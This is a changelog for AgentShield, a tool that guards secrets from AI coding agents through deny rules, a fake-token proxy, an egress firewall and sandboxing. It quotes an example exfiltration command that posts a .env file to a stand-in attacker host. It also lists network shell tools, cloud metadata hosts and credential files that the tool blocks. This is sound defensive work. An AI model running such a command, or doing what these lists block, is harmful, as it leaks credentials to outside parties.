# Changelog

All notable changes to **AgentShield** (`@ritualdev-lab/agentshield`) are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

## [Unreleased]

## [0.3.1] - 2026-12-23

### Fixed
- **Shell Command Egress & IMDS Bypass Hardening (`src/egress-filter.ts`, `src/sandbox.ts`, `#171`)**: Added shell argument tokenization and per-tool destination extraction across `curl`, `wget`, `iwr`/`irm`, `nc`/`ncat`, `socat`, `telnet`, `ssh`, and `ping` to block scheme-less metadata hostnames (`metadata.google.internal`, `instance-data`), C2 domains (`*.ngrok.io`), flag-order-agnostic domain allowlist bypasses, IPv4-mapped IPv6 forms (`[::ffff:127.0.0.1]`), quote-splitting, non-HTTP schemes, and normalized shell variants using single-pass ANSI-C decoding.

## [0.3.0] - 2026-12-23

### Added
- **Hard Deny Wall (`agentshield protect`, `deny`, `allow`, `hook pre-tool`) (`src/protect.ts`, `src/cli.ts`)**: Single-command setup writing `.agentshield/deny.json`, syncing `.gitignore`/`.claudeignore`/`.cursorignore`, wiring Claude Code, Cursor, Windsurf `PreToolUse` hooks + git pre-commit gate, and exiting `2` on denied secret file/pattern reads or searches.
- **Encrypted Local Vault & Fake-Token Proxy (`agentshield vault`, `agentshield proxy-run`) (`src/fake-token-proxy.ts`)**: Stores real API keys encrypted at rest with AES-256-GCM (`~/.agentshield/vault.enc.json`), hands AI agents `shld_proxy_<id>` placeholders, injects real secrets only over outbound HTTP/HTTPS `CONNECT` requests to per-key allowlisted domains, and scrubs echoed secrets from upstream responses.
- **Outbound Domain Firewall (`src/egress-filter.ts`, `src/protect.ts`, `src/mcp-wrapper.ts`, `src/mcp-proxy.ts`)**: Hard-blocks Bash/MCP/WebFetch file-upload exfiltration (`curl -d @.env https://evil.example`, `wget --post-file=...`) and unapproved external domains, customizable via `allow-domain` / `deny-domain`.
- **Loop & Spend Circuit Breaker + Blocked & Saved ROI Ledger (`agentshield stats`, `circuit-breaker`) (`src/circuit-breaker.ts`)**: Auto-kills repeated identical failing loops and session spend/call caps, persists prevented incident counts & estimated savings in `~/.agentshield/savings-stats.json`, and supports `--sync` to `https://shield.ritualdev.in`.

## [0.2.10] - 2026-12-18

### Fixed
- **CLI `exec --` Delimiter & Dry-Run Parity (`src/cli.ts`)**: Strip leading `--` argument separator in `exec`/`run`, isolate CLI `--version`/`--help` parsing to flags before `--`, honor `--dry-run` without writing files in `init-claude` and `init-cursor`, and exit cleanly in `init-cursor`.
- **Dual-Stack IPv4-First Networking & Air-Gapped Startup (`src/cli.ts`, `src/remote-policy.ts`)**: Default Node DNS resolution to `ipv4first`, skip remote policy HTTP calls in `--air-gapped` mode and local-only utility commands (`demo`, `benchmark`, `badge`, `init*`, `diagnostics`, `integrations`, `migrate`, `bounty-verify`), avoiding 8-second IPv6 timeouts.
- **Redactor Idempotency & Symbolic Password Detection (`src/engine.ts`, `src/patterns.ts`)**: Skip already-redacted `[AGENT_SHIELD:...]` / `[AGENTSHIELD_REDACTED:...]` spans so `scan -> redact -> scan` never double-wraps tokens, and expand `generic-secret-assignment` to cover `*_PASS_TOKEN` and mid-value symbols such as `$` while keeping `$ENV_VAR` references excluded.
- **Diagnostics Encoding (`src/dx.ts`)**: Fixed UTF-8 em-dash mojibake in `audit-only` onboarding template and `agentshield-config` diagnostic strings.

## [0.2.9] - 2026-12-18

### Fixed
- **Per-File Workspace Scan, Span Deduplication & Remediation (`src/scan-workspace.ts`, `src/engine.ts`, `src/cli.ts`)**: `agentshield scan <dir>` now scans directory files individually with true relative `file:line:col` locations and single-line redacted previews, skips lockfiles (`package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `Cargo.lock`) by default with `--include-lockfiles` opt-in, deduplicates overlapping token spans (keeping specific/higher-severity rules over generic assignments), and prints concrete finding-tailored next steps.

## [0.2.8] - 2026-12-18

### Added
- **Zero-Touch Fleet Enrollment & Background Daemon (`src/fleet-enroll.ts`, `src/cli.ts`)**: Added `agentshield fleet-enroll [--all-users] [--dry-run] [--json] [--quiet]` to wire AI coding IDEs across all OS user profiles (Claude Code/Desktop, Cursor, Windsurf, Antigravity, VS Code Copilot, Cline/Roo, OpenCode, Codex) and report Shadow-AI tools, plus `agentshield fleet-daemon [--once | install]` with an offline JSONL telemetry spool (`~/.agentshield/telemetry-queue.jsonl`) and OS service registration (`windows-schtasks`, `macos-launchd`, `linux-systemd`).
- **Standalone Native Installers (`scripts/build-standalone.mjs`, `.github/workflows/release-installers.yml`)**: Added self-contained single-binary builds (`dist-installers/agentshield.cjs` + Bun native executables) packaged as Windows WiX `.msi` (`ORG_ID`, `ENROLL_TOKEN`, `ENDPOINT` marked `Secure="yes"`), macOS universal `.pkg`, and Linux `.deb` (`amd64` / `arm64`) with `SHA256SUMS-installers.txt`.

## [0.2.7] - 2026-12-16

### Fixed
- **Dual-Stack Control Plane Timeout (`src/remote-policy.ts`, `src/cli.ts`)**: Raised `fetchRemotePolicy` default timeout to `10000 ms` (`8000 ms` on CLI startup overlay and `5000 ms` on ECDSA public-key lookup) to avoid premature aborts on dual-stack IPv6 fallback networks.

## [0.2.6] - 2026-12-16

### Added
- **Control Plane Governance (`src/remote-policy.ts`, `src/cli.ts`)**: Added `X-Shield-Signature` ECDSA P-256 verification for cached org policies, non-overridable locked org rules (`deniedCommands`, `blockedPatterns`), Break-Glass `auditOnly` mode support, and zero-touch MDM enrollment (`%ProgramData%\RitualDev\enroll.json` on Windows, `/etc/ritualdev/enroll.json` on macOS/Linux).

### Docs
- Aligned `SOC2_ISO27001_COMPLIANCE.md` matrix with live CI checks and SHA-256 hash-chained audit archival.

## [0.2.3] - 2026-12-07

### Security
- **Streaming Forced-Cut Boundary Scan (`src/interceptor.ts`)**: Applied secret boundary scanning to the `maxUnbrokenBuffer` forced-cut path so credentials straddling forced splits are kept whole for redaction.
- **Shell Readers, Full-Path Env Dumpers & Kernel Paths (`src/sandbox.ts`, `src/kernel.ts`, `src/protected-paths.ts`)**: Blocked additional text/file filters (`sort`, `cut`, `tr`, `rev`, `jq`, `uniq`, `split`, etc.), input redirections/dot-sourcing, full-path `/usr/bin/env` and `/usr/bin/printenv` invocations, and hardened `verifyTargetPaths` for `.env`, `.npmrc`, `.netrc`, `id_rsa`, `id_ed25519`, and `id_ecdsa`.
- **MCP Method Inspection & `.env` Redaction (`src/mcp-wrapper.ts`, `src/mcp-proxy.ts`, `src/patterns.ts`)**: Extended protected-path and URI inspection to `resources/read`, `resources/subscribe`, and `prompts/get`, exposed `TransparentMcpWrapper.inspectResponse`, and broadened `.env` credential-assignment redaction.

### Changed
- Aligned `README.md`, `SECURITY.md`, `src/cli.ts`, and `src/github-app.ts` on Safe Harbor & Hall of Fame recognition (no monetary bounties) and updated security contact routing to GitHub Private Vulnerability Reporting and `developer@ritualdev.in`.
- Copy-paste `mcpServers` JSON configuration snippet for Claude Desktop, Cursor, and Windsurf in `README.md`.

## [0.2.2] - 2026-11-24

### Added
- Kernel OS isolation (`Seatbelt`, `Bubblewrap`, `Landlock`, Windows `AppContainer`), `--require-isolation` strict enforcement, ReDoS-safe secret detector, zero-trust in-memory surrogate injection, and SARIF/CI security gate.
- Cross-language runtime defense SDKs for Python (`agentshield-defense`), Go, Rust, and stdio sidecar daemon.
